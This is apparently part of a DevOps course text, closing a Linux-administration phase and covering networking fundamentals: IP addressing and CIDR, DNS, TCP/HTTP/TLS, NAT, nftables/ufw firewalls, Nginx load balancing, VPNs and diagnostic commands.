*Answer:* (1) **Golden OS baseline:** Ubuntu 26.04 LTS (consistent `glibc` for JVM + CUDA/PyTorch) with LVM or dedicated **XFS** data/log volumes mounted via UUID + `nofail` + `noatime`; pin kernel + NVIDIA driver versions on GPU nodes. (2) **Access & identity:** zero inbound port 22 via AWS SSM (or bastion + short-lived SSH CA certs / Ed25519 + `AllowGroups nexusops` + `01-` hardened `sshd_config.d`), non-login system accounts (`nexusapp`, `nexusops`), least-privilege `sudoers.d` aliases. (3) **Service isolation:** sandboxed `systemd` units (`NoNewPrivileges=true`, `ProtectSystem=strict`, `MemoryMax=`, `CPUQuota=`, `SuccessExitStatus=143`) with secret delivery via `0600` files populated from Secrets Manager/Vault. (4) **Observability & automation:** persistent capped `journald`, `chrony` with NTS, `syshealth.sh`/`disk_guard.sh` JSON probes on `systemd` timers (later scraped by Prometheus in Phase 14), redacted `bundle_diag.sh` for incidents, and configuration drift eliminated via Ansible (Phase 05) → Packer/Terraform (Phase 10) → Kubernetes (Phase 12).

---

<!-- SOURCE: chapters/phase_01_linux/08_phase01_summary_and_references.md -->

# Phase 01 Summary, Checkpoints, and Handoff to Phase 02

## Topics Covered (All 20 of 20 Completed)

| # | Topic | Section |
| :---: | :--- | :--- |
| 1–2 | Introduction to Linux & Distributions (Ubuntu 26.04/24.04, Debian 13.8, RHEL 10.3, Alpine 3.25.1) | 1.1 |
| 3–4 | Linux Architecture, Kernel vs. User Space, Syscalls, LSM Hooks | 1.2 |
| 5 | Shell, Terminal, TTY/PTY, `/bin/sh` (`dash`) vs. `bash` | 1.3 |
| 6 | Filesystem Hierarchy (FHS 3.0, `/usr`-merge, virtual `/proc`, `/sys`, `/dev`) | 1.4 |
| 7 | File/Directory Operations, Inodes, Hard Links vs. Symlinks, Open-Deleted Files | 1.5 |
| 8 | POSIX Permissions, `umask`, SUID/SGID/Sticky, ACLs, `chattr`, AppArmor/SELinux | 1.6 |
| 9 | Users, Groups, `/etc/passwd` & `/etc/shadow`, Service Accounts, Scoped `sudoers.d` | 1.7 |
| 10 | Process Management, `clone`/`execve`, States (`R/S/D/T/Z`), Signals, `/proc/<pid>` | 1.8 |
| 11 | CPU (`EEVDF`, `sched_ext`), Memory (Page Cache, `MemAvailable`, Swap, OOM), cgroups v2, Namespaces | 1.9 |
| 12 | Disk Management, Block Devices, GPT/MBR, `ext4`/`XFS`/`btrfs`, LVM, UUID `/etc/fstab` | 1.10 |
| 13 | `systemd`, PID 1 Boot, Targets, Drop-in Overrides, Sandboxing, `systemd-analyze security` | 1.11 |
| 14 | Package Management (`apt`/`dnf`/`apk`), Signed Repos, Version Locking | 1.12 |
| 15 | OpenSSH 9.6/10.2 (`ssh.socket`, `sshd-auth`, DSA removal, `mlkem768x25519-sha256`, `ProxyJump`) | 1.13 |
| 16 | Log Management, Persistent `journald`, `rsyslog`, `logrotate`, Chrony 4.8 NTS | 1.14 |
| 17 | Cron Jobs (`flock`) vs. `systemd` Timers (`Persistent=true`, jitter) | 1.15 |
| 18 | Environment Variables, Login vs. Non-Login Shells, Secret Hygiene | 1.16 |
| 19 | Production Bash 5.2+/5.3+ Scripting (`set -Eeuo pipefail`, `trap`, arrays, `shellcheck`) | 1.17 |
| 20 | Systematic Linux Troubleshooting (USE Method, 60-Second Triage, Top 10 Incidents) | 1.18 |

## Teaching Standard Checklist (A–I)

- [x] **A. Fundamentals** — internals, purpose, when to use / avoid across every core domain
- [x] **B. Architecture** — 8+ Mermaid diagrams (kernel/syscall, FHS, inodes, process states, memory/OOM, storage/LVM, `systemd` boot, SSH 10+ handshake, logging pipeline, triage flowchart, Project 01 architecture)
- [x] **C. Technical Implementation** — verified December 2026 commands, configs, hardened `systemd` unit, OpenSSH drop-in, runnable project
- [x] **D. Industry-Level Application** — startups, SaaS, FinTech, product orgs, enterprises, cloud-native, AI/GPU nodes
- [x] **E. Trade-Off Analysis** — distros, filesystems, remote access, init/scheduling, Bash vs. Python
- [x] **F. Troubleshooting** — USE method, triage ladder, top 10 incident runbook, toolkit bug lessons
- [x] **G. Production Best Practices** — security, reliability, HA, performance, cost checklist
- [x] **H. Practical Exercises** — 12 graded drills (4 beginner, 4 intermediate, 4 advanced)
- [x] **I. Interview Preparation** — 15 detailed Q&A (fundamental through scenario & architecture design)

## Project Deliverables Summary

- **Project:** *NexusOps Linux Server Administration & Automation Toolkit* (`projects/phase-01-linux-admin-toolkit/`)
- **Artifacts:** 7 executable scripts, 2 shared libraries, 4 `systemd` units/overrides, OpenSSH drop-in, cron fallback, `logrotate` rule, `sudoers.d` template, `Makefile`, `README.md`, 3 test fixtures, automated offline test suite.
- **Dependency Handoff to Phase 02:** `nexus-app-01` now has a hardened, self-monitoring OS baseline. In **Phase 02 (Computer Networking for Software and AI Engineers)**, we will layer TCP/IP, CIDR, DNS, TLS, firewalls (`ufw`/`nftables`), socket diagnostics (`ss`, `curl`, `dig`, `tcpdump`), and configure **Nginx as a TLS reverse proxy & load balancer** fronting multiple Spring Boot services on this Linux foundation!

## Ready for Next Phase

When you are ready to proceed, reply:

```text
CONTINUE TO PHASE 02
```

---

<!-- SOURCE: chapters/phase_02_networking/01_part1_models_ip_cidr_dns_routing.md -->

# Phase 02 — Computer Networking for Software and AI Engineers

> **Verified Phase 02 Baseline (December 2026):**  
> **OS & Firewall:** Ubuntu 26.04 LTS (`nftables` default, `systemd-resolved`, `iproute2`, WireGuard kernel module)  
> **Edge & TLS:** **NGINX 1.30.x** stable (`1.30.9`; `1.28.x` EOL Apr 2026 — using modern `http2 on;` directive!), **OpenSSL 3.5 LTS** (TLS 1.3)  
> **Application Backends:** **Java 25 LTS / Spring Boot 4.2.x** (`server.request.header.forwarded.strategy: web-server | framework`)  
> **Phase Project:** `projects/phase-02-nginx-reverse-proxy/` — *NexusFlow Edge Gateway: Hardened Nginx Reverse Proxy & Load Balancer*

---

## 2.1 OSI Model and TCP/IP Model (Topics 1–2)

### A. Fundamentals

Every API call from a React browser to a Spring Boot microservice, every database query to PostgreSQL, and every streaming token returned by a vLLM server traverses a **layered protocol stack**. Layering lets each layer evolve independently (for example, swapping copper Ethernet for Wi-Fi or AWS ENI without rewriting HTTP or Spring Boot).

- **OSI Model (7 layers):** Conceptual troubleshooting reference separating physical transmission from application semantics.
- **TCP/IP Model (4 layers):** The practical implementation actually running inside the Linux kernel network stack and the Internet.

### B. Layered Mapping & Encapsulation Architecture

```mermaid
flowchart TB
    subgraph OSI["OSI 7-Layer Reference Model"]
        O7["L7 Application (HTTP/2, HTTP/3, DNS, gRPC, SSH)"]
        O6["L6 Presentation (TLS 1.3 Encryption, JSON/Protobuf)"]
        O5["L5 Session (TLS/HTTP2 Streams, Dialog Mgmt)"]
        O4["L4 Transport (TCP, UDP, QUIC — Ports)"]
        O3["L3 Network (IPv4, IPv6, ICMP — Routing)"]
        O2["L2 Data Link (Ethernet, Wi-Fi, ARP — MAC)"]
        O1["L1 Physical (Fiber, Copper, Radio — Bits)"]
        O7 --> O6 --> O5 --> O4 --> O3 --> O2 --> O1
    end

    subgraph TCPIP["TCP/IP 4-Layer Practical Model"]
        T4["Application (HTTP, DNS, TLS, SSH, gRPC)"]
        T3["Transport (TCP / UDP) -> Segment / Datagram"]
        T2["Internet (IPv4 / IPv6 / ICMP) -> Packet"]
        T1["Link / Network Access (Ethernet, ARP, NIC) -> Frame"]
        T4 --> T3 --> T2 --> T1
    end
```

**Encapsulation on the wire:** As your Spring Boot JSON payload descends the stack, each layer wraps the previous payload with its own **header** (and L2 adds a trailer checksum):

`[Ethernet Header | IPv4/IPv6 Header | TCP Header | TLS Record | HTTP/2 Payload | FCS]`

When a packet arrives at an AWS EC2 instance's virtual NIC, the Linux kernel peels headers off in reverse order (`L2 → L3 → L4 → socket buffer`) and wakes the waiting `nginx` or `java` process via `epoll_wait()`.

> **DevOps / SRE Mental Model:** Always tag incidents with a layer:
> - **L2/L3:** wrong VPC subnet route, missing Internet Gateway, SG/NACL IP block, MTU blackhole
> - **L4:** port closed (`Connection refused` = TCP RST), firewall silent drop (timeout), `TIME_WAIT` exhaustion
> - **L7:** HTTP `502 Bad Gateway` (upstream dead), `504 Gateway Timeout` (slow query/LLM inference), `404`/`401`, wrong `Host` header, CORS, expired TLS certificate

---

## 2.2 IPv4, IPv6, Subnetting, and CIDR (Topics 3–4)

### A. IPv4 vs. IPv6

| Property | **IPv4** | **IPv6** |
| :--- | :--- | :--- |
| **Address Width** | 32 bits (`4.3 billion` total; exhausted!) | 128 bits (`3.4 × 10³⁸`; eliminates NAT need) |
| **Notation** | Dotted quad: `10.20.1.15` | Colon hex: `2001:db8:abcd::1` (zero-compressed) |
| **Private / Docs Ranges** | RFC 1918: `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`; Docs: `192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24` | ULA: `fc00::/7`; Link-local: `fe80::/10`; Docs: `2001:db8::/32` |
| **Loopback** | `127.0.0.1` (`127.0.0.0/8`) | `::1` |
| **Neighbor Discovery** | ARP (broadcast) | NDP over ICMPv6 (multicast) |

> **Cloud/Kubernetes Warning:** Never pick `172.17.0.0/16` (Docker default bridge) or overlapping RFC 1918 blocks for AWS VPCs you plan to peer or connect via VPN! Design non-overlapping ranges up front (e.g., `10.20.0.0/16` prod, `10.21.0.0/16` staging, `10.30.0.0/16` dev). Also remember: **blocking ALL ICMPv6 breaks IPv6 connectivity** (NDP + Path MTU Discovery!).

### B. CIDR (Classless Inter-Domain Routing) Cheat Sheet

CIDR notation `A.B.C.D/N` fixes the first **`N`** bits as the **network prefix** and leaves **`32 - N`** bits for **host addresses**. Total addresses = `2^(32-N)`.

| Prefix | Netmask | Total IPs | Usable (Standard Linux) | Usable (**AWS VPC Subnet***) | Typical Enterprise Use |
| :---: | :--- | ---: | ---: | ---: | :--- |
| `/32` | `255.255.255.255` | 1 | 1 | N/A | Single-host firewall rule, Elastic IP, loopback route |
| `/28` | `255.255.255.240` | 16 | 14 | 11 | Tiny dedicated endpoint/transit subnet |
| `/24` | `255.255.255.0` | 256 | 254 | 251 | Standard app/DB tier subnet, office LAN |
| `/22` | `255.255.252.0` | 1,024 | 1,022 | 1,019 | Medium Kubernetes worker-node subnet |
| `/20` | `255.255.240.0` | 4,096 | 4,094 | 4,091 | Large EKS pod-density subnet (VPC CNI allocates 1 IP/pod!) |
| `/16` | `255.255.0.0` | 65,536 | 65,534 | 65,531 | Entire AWS VPC or large cluster Pod CIDR |

*\*AWS reserves **5** IPs per subnet: `.0` network, `.1` VPC router, `.2` DNS, `.3` future use, and last address broadcast.*

**Worked Example — Splitting `10.20.0.0/16` for NexusFlow (Phase 11 VPC preview):**
- Public Edge Subnets (ALB / NAT GW): `10.20.0.0/24` (AZ-a), `10.20.1.0/24` (AZ-b)
- Private App / EKS Subnets: `10.20.16.0/20` (AZ-a: `10.20.16.0–10.20.31.255`), `10.20.32.0/20` (AZ-b: `10.20.32.0–10.20.47.255`)
- Private Data Subnets (RDS / Redis / MSK): `10.20.64.0/24` (AZ-a), `10.20.65.0/24` (AZ-b)
- Notice: zero overlap, clean room to add AZ-c or AI GPU subnets (`10.20.80.0/22`).

---

## 2.3 DNS — Domain Name System (Topic 5)

### A. Resolution Sequence Diagram

```mermaid
sequenceDiagram
    participant App as "Client / Browser / curl"
    participant Stub as "systemd-resolved (127.0.0.53)"
    participant Rec as "Recursive Resolver (VPC .2 / 1.1.1.1)"
    participant Root as "Root Nameserver (.)"
    participant TLD as "TLD Nameserver (.example / .com)"
    participant Auth as "Authoritative NS (Route 53 / Cloudflare)"

    App->>Stub: Query A api.nexusflow.example
    Stub->>Rec: Cache miss -> forward recursive query (UDP/53)
    Rec->>Root: Ask for api.nexusflow.example
    Root-->>Rec: Referral -> TLD NS for .example
    Rec->>TLD: Ask for api.nexusflow.example
    TLD-->>Rec: Referral -> Auth NS for nexusflow.example
    Rec->>Auth: Ask for api.nexusflow.example
    Auth-->>Rec: Answer: A 203.0.113.20 (TTL=300s)
    Rec-->>Stub: Cached Answer (TTL=300s)
    Stub-->>App: 203.0.113.20
```

### B. Essential Record Types

| Record | Purpose | Example / Production Gotcha |
| :---: | :--- | :--- |
| `A` / `AAAA` | Hostname → IPv4 / IPv6 | `api.nexusflow.example → 203.0.113.20` |
| `CNAME` | Alias → another hostname | **Cannot exist at zone apex** (`nexusflow.example`) — violates RFC! Use cloud `ALIAS`/flattening |
| `NS` / `SOA` | Zone delegation & zone authority/negative-TTL metadata | High negative cache TTL makes typo rollbacks painful |
| `TXT` | Verification, SPF, DKIM, DMARC | Essential for email deliverability & ACME DNS-01 TLS certs |
| `MX` | Mail server routing + priority | Lower number = higher priority |
| `PTR` | Reverse DNS (IP → hostname) | Used by email reputation & audit logs |
| `CAA` | Restricts which Certificate Authorities may issue TLS certs | `0 issue "letsencrypt.org"` — blocks rogue cert issuance! |
| `SRV` | Service discovery (`host:port`) | Internal service registries, Kerberos, legacy Consul |

**Linux Resolution Order (`/etc/nsswitch.conf`):**
```text
hosts: files dns
```
`files` checks `/etc/hosts` first, then `dns` consults `/etc/resolv.conf` (managed by `systemd-resolved` stub `127.0.0.53` on Ubuntu 24.04/26.04!). **DNS debugging rule:** check `resolvectl status` on Ubuntu—editing `/etc/resolv.conf` directly gets overwritten on reboot.

> **Kubernetes `ndots:5` Gotcha (Preview for Phase 12):** Inside K8s pods, `/etc/resolv.conf` sets `ndots:5`, causing a call to `api.openai.com` (only 2 dots) to fire 4 extra search-domain lookups before trying the absolute domain—tripling latency and CoreDNS load! Append a trailing dot (`api.openai.com.`) or lower `ndots` when making high-QPS external API/LLM calls.

---

## 2.4 DHCP, ARP, and IP Routing (Topics 6–8)

### A. DHCP (Dynamic Host Configuration Protocol — UDP 67/68)
Assigns IP address, subnet mask, default gateway, DNS servers, and lease time via the 4-step **DORA** handshake:
1. **D**iscover (client broadcasts `255.255.255.255:67`)
2. **O**ffer (DHCP server offers candidate IP + lease)
3. **R**equest (client formally requests that IP)
4. **A**cknowledge (server commits lease; client binds IP)

### B. ARP (Address Resolution Protocol — L2/L3 Bridge)
Within a single broadcast subnet (`10.20.1.0/24`), Ethernet switches forward by **MAC address**, not IP. To send a frame to `10.20.1.1` (default gateway), the host checks its ARP/neighbor cache (`ip neigh`) and, if missing, broadcasts *"Who has 10.20.1.1? Tell 10.20.1.15"*. IPv6 replaces ARP with **NDP** (Neighbor Discovery Protocol) using ICMPv6 multicast.

### C. Routing & Longest-Prefix Match

When a Linux host transmits a packet, the kernel checks the routing table (`ip route show`) and selects the **most specific matching prefix** (**longest-prefix match**):
- `10.20.1.0/24 dev eth0 proto kernel src 10.20.1.15` → direct L2 delivery (no router needed)
- `10.30.0.0/16 via 10.20.1.254 dev wg0` → static VPN route (`/16` beats `/0`)
- `default via 10.20.1.1 dev eth0` → `0.0.0.0/0` fallback gateway for the Internet

```bash
# Modern iproute2 commands (NEVER rely on deprecated net-tools: ifconfig, route, arp, netstat!)
ip -br addr show                   # Concise interface + IPv4/IPv6 overview
ip route show                      # Routing table
ip route get 1.1.1.1               # Exact route, src IP, and egress interface kernel will pick!
ip neigh show                      # ARP / IPv6 NDP neighbor cache
resolvectl status                  # Ubuntu systemd-resolved active DNS servers
```

> **Legacy vs. Modern Shift:** Replace deprecated `ifconfig`, `route`, `arp`, and `netstat` (`net-tools`) with **`ip addr`**, **`ip route`**, **`ip neigh`**, and **`ss`** (`iproute2`), which talk directly to Linux Netlink sockets and handle IPv6, policy routing, and high connection counts accurately.

---

<!-- SOURCE: chapters/phase_02_networking/02_part2_transport_http_tls_sockets_nat.md -->

# Phase 02 (Part 2) — TCP/UDP, HTTP/1.1–3, TLS 1.3, Sockets, and NAT

## 2.5 TCP vs. UDP (Topic 9)

### A. Fundamentals & Comparison

| Feature | **TCP** (Transmission Control Protocol) | **UDP** (User Datagram Protocol) |
| :--- | :--- | :--- |
| **Connection** | Stateful (3-way handshake + teardown) | Connectionless (fire-and-forget datagrams) |
| **Reliability & Order** | Retransmissions, ACKs, strict byte-stream ordering | No delivery or order guarantee (app handles it) |
| **Overhead / Latency** | 20-byte header + handshake RTT + head-of-line blocking | 8-byte header, 0-RTT connection setup |
| **Flow / Congestion Control** | Sliding window, CUBIC (default) or **BBR** | None at L4 (QUIC adds its own in L4.5!) |
| **Production Uses** | HTTP/1.1, HTTP/2, PostgreSQL, Redis, Kafka, gRPC, SSH | DNS queries, NTP/Chrony, WireGuard VPN, WebRTC, **HTTP/3 (QUIC)** |

### B. TCP Three-Way Handshake & Teardown

```mermaid
sequenceDiagram
    participant C as "Client (curl / Browser)"
    participant S as "Server (Nginx :443)"

    Note over C,S: Connection Setup (1 RTT)
    C->>S: SYN (seq=100, MSS=1460)
    S-->>C: SYN-ACK (seq=500, ack=101)
    C->>S: ACK (seq=101, ack=501)
    Note over C,S: ESTABLISHED — Bidirectional byte stream

    Note over C,S: Graceful Close
    C->>S: FIN
    S-->>C: ACK
    S-->>C: FIN
    C->>S: ACK (client enters TIME_WAIT for 2*MSL ~60s on Linux)
```

> **Production Gotcha — `TIME_WAIT` Exhaustion & `TCP RST`:**
> - **Active closer holds `TIME_WAIT`** (preventing delayed duplicate packets from corrupting a recycled 4-tuple). If a proxy opens *new* backend TCP connections for every HTTP request instead of using **HTTP keep-alive connection pooling**, ephemeral ports (`32768–60999` ≈ 28k ports) exhaust under ~500 req/s! **Always configure `keepalive` in Nginx `upstream` blocks!**
> - **`Connection refused` (`RST`)** = packet reached host OS, **nothing listening** on that port (or actively rejected).
> - **`Connection timed out`** = packet **silently dropped** (firewall/Security Group/NACL/blackhole route).

---

## 2.6 HTTP, HTTPS, HTTP/2, and HTTP/3 (Topic 10)

### A. Protocol Evolution

| Generation | Transport | Multiplexing | Head-of-Line (HoL) Blocking | Key Nginx 1.30 Directive |
| :--- | :--- | :--- | :--- | :--- |
| **HTTP/1.1** | TCP | No (1 req/conn unless pipelined — rarely used) | Yes (browser opens 6 TCP conns/origin) | Default (`proxy_http_version 1.1;`) |
| **HTTP/2** | TCP + TLS | Yes (binary frames, streams on 1 TCP conn) | L7 solved; **L4 TCP packet loss still stalls all streams** | **`http2 on;`** *(replaces deprecated `listen ... http2;`)* |
| **HTTP/3** | **QUIC (UDP 443) + TLS 1.3** | Yes (independent encrypted streams) | **Eliminated** (loss on 1 stream never blocks others!) | `listen 443 quic reuseport; http3 on;` |

**High-Signal HTTP Status Codes for DevOps & Microservices:**
- `2xx`: `200 OK`, `201 Created`, `204 No Content`
- `3xx`: `301 Moved Permanently` (cached aggressively!), `302/307 Found/Temp Redirect` (`307` preserves POST method!), `304 Not Modified`
- `4xx` *(client/edge)*: `400 Bad Request`, `401 Unauthorized` (missing/bad auth), `403 Forbidden` (authenticated, denied!), `404 Not Found`, `413 Payload Too Large` (Nginx default `client_max_body_size 1m` breaks file/RAG PDF uploads!), `429 Too Many Requests` (rate limit)
- `5xx` *(server/proxy)*: `500 Internal Server Error`, **`502 Bad Gateway`** (Nginx couldn't connect to upstream or invalid response), `503 Service Unavailable` (maintenance/overloaded), **`504 Gateway Timeout`** (upstream exceeded `proxy_read_timeout` — **classic LLM/RAG slow-response error!**)

**Safe vs. Idempotent Methods (Critical for Nginx Retries & Microservices!):**  
`GET`, `HEAD`, `OPTIONS` are safe & idempotent (safe to retry). `PUT` & `DELETE` are idempotent. **`POST` is NOT idempotent** — never blindly retry timed-out `POST /orders` inside Nginx (`proxy_next_upstream`), or you will double-charge customers unless you implement an idempotency key!

---

## 2.7 TLS/SSL and Public Key Infrastructure (Topic 11)

### A. TLS 1.3 Handshake (OpenSSL 3.5 LTS Baseline)

Modern HTTPS uses **TLS 1.3** (RFC 8446); SSLv2/v3, TLS 1.0, and TLS 1.1 are **obsolete and disabled**. TLS 1.3 cuts handshake latency from 2-RTT (TLS 1.2) to **1-RTT**, mandates Perfect Forward Secrecy (ephemeral ECDHE), and drops weak ciphers (RC4, CBC, SHA-1, static RSA).

```mermaid
sequenceDiagram
    participant C as "Client"
    participant S as "Nginx 1.30 (OpenSSL 3.5 LTS)"

    C->>S: ClientHello (TLS 1.3, ciphers, SNI="api.nexusflow.example", ALPN=["h2","http/1.1"], key_share)
    S-->>C: ServerHello (selected cipher AES_256_GCM / CHACHA20, server key_share)
    Note over C,S: Handshake traffic now encrypted!
    S-->>C: EncryptedExtensions + X.509 Certificate Chain + CertificateVerify + Finished
    C->>C: Verify SAN matches hostname, expiry, CA trust chain, signature
    C-->>S: Finished + Encrypted HTTP/2 Request (1-RTT complete!)
```

**Core Concepts Every Engineer Must Know:**
- **SNI (Server Name Indication):** Sends the hostname in `ClientHello` so one IP (`443`) can host dozens of distinct TLS certificates.
- **SAN (Subject Alternative Name):** Modern browsers/Java/Python check **SAN**, *never* legacy `CN` (Common Name). Self-signed certs without SAN fail verification!
- **ALPN:** Negotiates `h2` vs `http/1.1` inside the TLS handshake (zero extra round-trip).
- **Certificate Chain:** Leaf cert → Intermediate CA cert(s) (`fullchain.pem`) → Root CA in OS trust store (`/etc/ssl/certs/ca-certificates.crt`). Missing intermediate certs cause `curl` to succeed on Mac/Windows browsers (which cache intermediates) while **crashing Java/Python/Linux clients**!
- **mTLS (Mutual TLS):** Both server *and* client present certificates—standard in FinTech service-to-service traffic and Kubernetes service meshes (Phases 12 & 15).
- **Automated Rotation:** Use **ACME / Let's Encrypt** (`certbot` or cloud ACM in Phase 11) for 90-day certs (and prepare for shorter industry lifetimes!). Expired certs remain one of the most preventable Sev-1 outages.

```bash
# Inspect live server TLS version, cipher, chain, SANs, and expiry date
echo | openssl s_client -connect api.nexusflow.example:443 -servername api.nexusflow.example 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName
```

---

## 2.8 Ports, Sockets, `epoll`, and NAT (Topics 12–13)

### A. Ports & Socket Tuples

A TCP connection is uniquely identified by a **5-tuple**: `(protocol, src_ip, src_port, dst_ip, dst_port)`.
- **Well-known ports (`0–1023`):** Require `root` or `CAP_NET_BIND_SERVICE` (`22` SSH, `53` DNS, `80` HTTP, `443` HTTPS).
- **Registered ports (`1024–49151`):** Apps & DBs (`5432` PostgreSQL, `6379` Redis, `8080` Spring Boot, `8000` FastAPI/vLLM, `9092` Kafka).
- **Ephemeral ports (`32768–60999` Linux default):** Source ports assigned automatically for outbound connections (`cat /proc/sys/net/ipv4/ip_local_port_range`).
- **Unix Domain Sockets (`unix:/run/app.sock`):** Bypass TCP/IP loopback framing entirely—lower latency and file-permission access control for same-host proxies.

### B. Linux Socket Architecture & High Concurrency (`epoll`)

Nginx serves tens of thousands of concurrent connections using a small pool of event-driven worker processes (`worker_processes auto;`) powered by Linux **`epoll`** (O(1) readiness notification) instead of spawning one OS thread per connection. When accepting traffic, tune/understand:
- `net.core.somaxconn`: kernel listen queue ceiling (default `4096` on modern kernels).
- `ulimit -n` / `worker_rlimit_nofile`: every proxied connection consumes **2 file descriptors** (client socket + upstream socket!).

### C. NAT — Network Address Translation (Topic 13)

NAT rewrites IP headers (and usually ports) inside the Linux kernel connection-tracking table (**`conntrack`**):

| NAT Type | Rewrites | Classic DevOps / Cloud Example |
| :--- | :--- | :--- |
| **SNAT / Masquerade** | **Source IP/port** of outbound traffic | Private EC2/EKS nodes reaching the Internet via an **AWS NAT Gateway** (Phase 11); outbound Docker bridge traffic |
| **DNAT (Port Forwarding)** | **Destination IP/port** of inbound traffic | Load balancer or `docker run -p 8080:8080` forwarding host port into container namespace; Kubernetes `Service` ClusterIP routing (`kube-proxy`) |
| **PAT** | Many private IPs → 1 public IP via unique source ports | Office Wi-Fi & NAT Gateways (~64k ports per destination IP — high-QPS API callers can hit NAT port exhaustion!) |

```bash
# Inspect active sockets, TCP state distribution, and ephemeral port range
ss -s
ss -tlnp
cat /proc/sys/net/ipv4/ip_local_port_range
sysctl net.core.somaxconn net.ipv4.tcp_congestion_control
```

---

<!-- SOURCE: chapters/phase_02_networking/03_part3_firewalls_proxies_lb_vpn_troubleshoot.md -->

# Phase 02 (Part 3) — Firewalls, Reverse Proxies, Load Balancing, VPNs, and Diagnostics

## 2.9 Firewalls: `nftables` and `ufw` (Topic 14)

### A. Modern Linux Packet Filtering Architecture

> **Legacy vs. Modern Shift — `nftables` Replaces `iptables`:**  
> Ubuntu 24.04/26.04, Debian 13, and RHEL 9/10 run **`nftables`** inside the kernel Netfilter framework (replacing legacy `iptables`, `ip6tables`, `arptables`, and `ebtables` with one unified atomic API). `ufw` (Uncomplicated Firewall) on Ubuntu is a friendly frontend that writes `nftables` rules underneath (via `iptables-nft`).

```mermaid
flowchart LR
    NIC["NIC Ingress"] --> PREROUTE["prerouting (DNAT)"]
    PREROUTE --> ROUTE{"Routing Decision"}
    ROUTE -- "For this host" --> INPUT["input hook (policy drop!)"]
    INPUT --> APP["Socket: Nginx :443 / SSH :22"]
    ROUTE -- "Pass-through (VPN/Docker)" --> FWD["forward hook"]
    APP --> OUTPUT["output hook"]
    OUTPUT --> POSTROUTE["postrouting (SNAT/Masquerade)"]
    FWD --> POSTROUTE
    POSTROUTE --> NICOUT["NIC Egress"]
```

**Production Principle — Defense in Depth:**
1. **Default-deny inbound (`policy drop`)**; accept loopback (`iif lo`) and **`ct state established,related`** first!
2. **Never expose Spring Boot (`8081/8082`), PostgreSQL (`5432`), Redis (`6379`), or `/actuator` directly** to the public interface—bind apps to `127.0.0.1` (same host) *and* drop direct ports in `nftables`/Cloud Security Groups.
3. **Open both TCP/443 and UDP/443** if enabling HTTP/3 (QUIC).
4. **Prevent SSH Lockout:** Always allow SSH (`tcp dport 22`) *before* activating `policy drop`, and use `nft -c -f /etc/nftables.conf` syntax-check first!

```bash
# Ubuntu UFW quick baseline (good for single-host startups)
sudo ufw default deny incoming
sudo ufw default allow outgoing
sudo ufw allow OpenSSH
sudo ufw allow 80/tcp
sudo ufw allow 443/tcp
sudo ufw status verbose

# Direct nftables atomic inspection & syntax validation (preferred for IaC/enterprises!)
sudo nft list ruleset
sudo nft -c -f /etc/nftables.conf
```

---

## 2.10 Reverse Proxies and Load Balancing (Topics 15–16)

### A. Forward Proxy vs. Reverse Proxy

- **Forward Proxy** sits in front of **clients** (outbound control, corporate filtering, egress allow-listing).
- **Reverse Proxy** sits in front of **servers** (TLS termination, routing, buffering, rate limiting, header sanitization, hiding backend topology, zero-downtime blue/green swaps).

### B. Load Balancing Algorithms & Health Checks

| Algorithm | How It Works | Best For | Pitfall |
| :--- | :--- | :--- | :--- |
| **Round Robin** | Cycles sequentially (supports `weight=`) | Homogeneous stateless REST APIs | Can overload a slow node hit by heavy queries |
| **Least Connections** (`least_conn`) | Sends to backend with fewest active requests | Variable latency APIs, **LLM/RAG inference**, mixed queries | Slight state bookkeeping |
| **IP Hash** (`ip_hash`) | Hashes client IP to sticky backend | Legacy stateful sessions | Uneven skew behind corporate NAT / mobile carriers |
| **Consistent Hash** (`hash $key consistent`) | Minimal remapping when nodes join/leave | Caching layers, prompt-prefix/KV-cache locality in LLMs! | Requires good key cardinality |

- **Passive health checks** (Nginx OSS): `max_fails=3 fail_timeout=30s` marks a backend down after 3 errors. *(Active probing requires Nginx Plus, HAProxy, Envoy, or Kubernetes readiness probes in Phase 12.)*
- **L4 vs. L7 Load Balancing:**
  - **L4 (TCP/UDP — NLB, HAProxy TCP, IPVS):** forwards raw packets without terminating TLS; ultra-low latency, massive throughput.
  - **L7 (HTTP/gRPC — Nginx, ALB, Envoy, Traefik):** inspects URLs, headers, cookies, terminates TLS, routes `/api/v1/orders` vs `/api/v1/ai/chat`, applies rate limits.

> **AI / LLM Streaming Gotcha (SSE & Token Streaming):**  
> Default Nginx **`proxy_buffering on;`** buffers upstream responses until a chunk fills—**freezing ChatGPT-style token streaming** so users see nothing for 10 seconds and then everything at once! On Server-Sent Events (`text/event-stream`) or streaming LLM routes, explicitly configure:
> `proxy_buffering off; proxy_cache off; proxy_read_timeout 300s; proxy_set_header Connection "";`

---

## 2.11 VPNs: WireGuard, OpenVPN, and IPsec (Topic 17)

A **VPN** encapsulates encrypted packets inside an outer IP/UDP tunnel so private admin surfaces (SSH, `/actuator`, PostgreSQL, Kubernetes API) stay completely off the public Internet.

| Dimension | **WireGuard** | **OpenVPN** | **IPsec (IKEv2)** |
| :--- | :--- | :--- | :--- |
| **Implementation** | **In-kernel Linux** (~4k lines of code!) | User-space daemon (TLS/OpenSSL) | Kernel + daemon (`strongSwan`) |
| **Crypto** | Modern fixed suite (Noise, Curve25519, ChaCha20-Poly1305) | Configurable TLS 1.3 / X.509 | Configurable (IKEv2/AES-GCM) |
| **Throughput & Latency** | **Fastest** (zero-copy kernel path, fast roaming!) | Moderate | High (hardware offload) |
| **Port / Firewall** | **UDP** (`51820`) — easily blocked by strict corporate Wi-Fi | UDP or **TCP/443** fallback | UDP 500/4500 (NAT traversal) |
| **Enterprise Fit** | DevOps admin VPNs, mesh overlays (Tailscale/Netbird) | Legacy corporate TCP/443 fallback | Site-to-site router/AWS VPC tunnels |

---

## 2.12 Network Troubleshooting & Essential CLI Toolkit (Topics 18–20)

### B. Layered Network Triage Flowchart

```mermaid
flowchart TD
    ERR["Network Failure: App Unreachable / Slow / 502 / 504"] --> DNS["L7 DNS: dig +short host & resolvectl"]
    DNS -- "NXDOMAIN / Wrong IP" --> FIXDNS["Fix DNS record, TTL, search domain, or /etc/hosts"]
    DNS -- "IP Correct" --> REACH["L3 Route/ICMP: ip route get IP & ping / mtr -rn"]
    REACH -- "100% loss" --> FIXL3["Note: ICMP may be blocked! Check TCP next; check SG/NACL/route table"]
    REACH -- "OK or ICMP blocked" --> PORT["L4 Socket: ss -tlnp (server) & curl -v / nc -vz IP PORT (client)"]
